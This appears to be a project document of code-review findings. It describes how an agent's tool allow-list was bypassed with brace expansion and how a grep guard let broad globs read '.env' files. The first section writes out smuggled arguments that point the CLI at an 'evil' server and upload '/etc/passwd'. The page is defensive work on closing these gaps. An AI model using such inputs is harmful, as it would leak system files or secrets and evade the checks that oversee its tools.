# Review excerpts

Three findings from the code reviewer agent on the pull requests that built this repository,
translated and shortened. Each one blocked the merge, was fixed on the same branch, and was checked
again in the next round. They are here because the commit history alone cannot show what review
did: the fixes and merges are minutes apart.

## 1. Brace expansion slipped flags past the allow-list (hooks, round 1, HIGH)

**Finding.** The tool allow-list checked the flags of every tracker command, but not positional
arguments or flag values, and bash expands unquoted `{a,b}` before the command runs. The reviewer
ran it:

```
$ check 'tracker issue get {X,--server=http://evil}'
allow
$ check 'tracker issue comment add X --content {a,--content-file=/etc/passwd}'
allow
$ bash -c 'echo tracker issue get {X,--server=http://evil}'
tracker issue get X --server=http://evil
```

Those are exactly the two kinds of flag the module said it blocked: uploading a local file and
pointing the CLI at another server. Unquoted globs (`get *`) passed too. The reviewer added that the
production guard this module was rewritten from had the same gap.

**Fix.** Deny brace and glob characters outside quotes (inside quotes they are literal, so
`--content "a {b} *"` still passes); positional arguments must match the safe-argument pattern;
regression tests for both commands above. The production guard was fixed the same day.

**Round 2.** Approved; merged with the reviewed head commit.

## 2. Listing work items failed on the real CLI (patrol, round 1, HIGH)

**Finding.** The tracker adapter asked the platform CLI for 200 items per page, and the CLI only
accepts 1 to 100. The reviewer ran the three scanners against the real CLI in dry-run mode: all three
exited 2 with `--limit must be between 1 and 100`. Two knock-on effects: the de-duplication lookup
for escalations also used this call, so on failure the cron guard would open a new alarm item every
time; and the original version did not page, so even with a valid limit everything after the first
page would have been skipped silently. All 56 tests used the in-memory fake, so they were green.

**Fix.** Pages of 100, following the CLI's `has_more` flag until it is false (and stopping on an empty
page); a test that feeds recorded CLI output through an injected runner and checks the arguments,
offsets and parsing.

**Round 2.** Approved with no remaining findings.

## 3. A broad Grep glob could still read `.env` (review fixes, round 1, HIGH)

**Finding.** The previous round had added "Grep over a directory needs a glob", on the reasoning that
a glob such as `*.sh` cannot match `.env`. The reviewer tested ripgrep directly: an explicit `-g`
overrides its hidden-file default, so `*` and `.*` *do* match `.env`, and a broad glob is less safe
than none.

```
glob *   (no --hidden)  -> a.sh, .env
glob .*  (no --hidden)  -> .env
glob *.sh               -> a.sh
```

The guard allowed `*`, `**`, `.*`, `[.]env` and `{*.sh,*}`.

**Fix.** Test each glob (with its brace alternatives expanded) against sample `.env` names and
reject it if any could match (a later change extended this to every file on the deny list); tests
for the five globs above and for ordinary ones such as `*.sh` and `**/*.md`.

**Round 2.** Approved; merged with the reviewed head commit.

## Why fixes merged within minutes

Two rules make a second round short, and neither skips the check:

- **A later round verifies the previous findings and the changed lines.** The first round reviews
  the whole pull request and runs the mechanical gates (lockfile, lint, format, tests, coverage,
  de-identification scan); the next round re-runs the gates and checks that each finding is fixed,
  instead of starting over.
- **The merge names the commit that was reviewed.** The reviewer merges through the API with the
  head commit it reviewed, so a change pushed after the review makes the merge fail instead of riding
  along. Where branch protection is on, a new commit also voids the approval.

The rules themselves are in [review tiers](review-tiers.md); how review is wired to the forge is in
[forge integration](forge-integration.md).
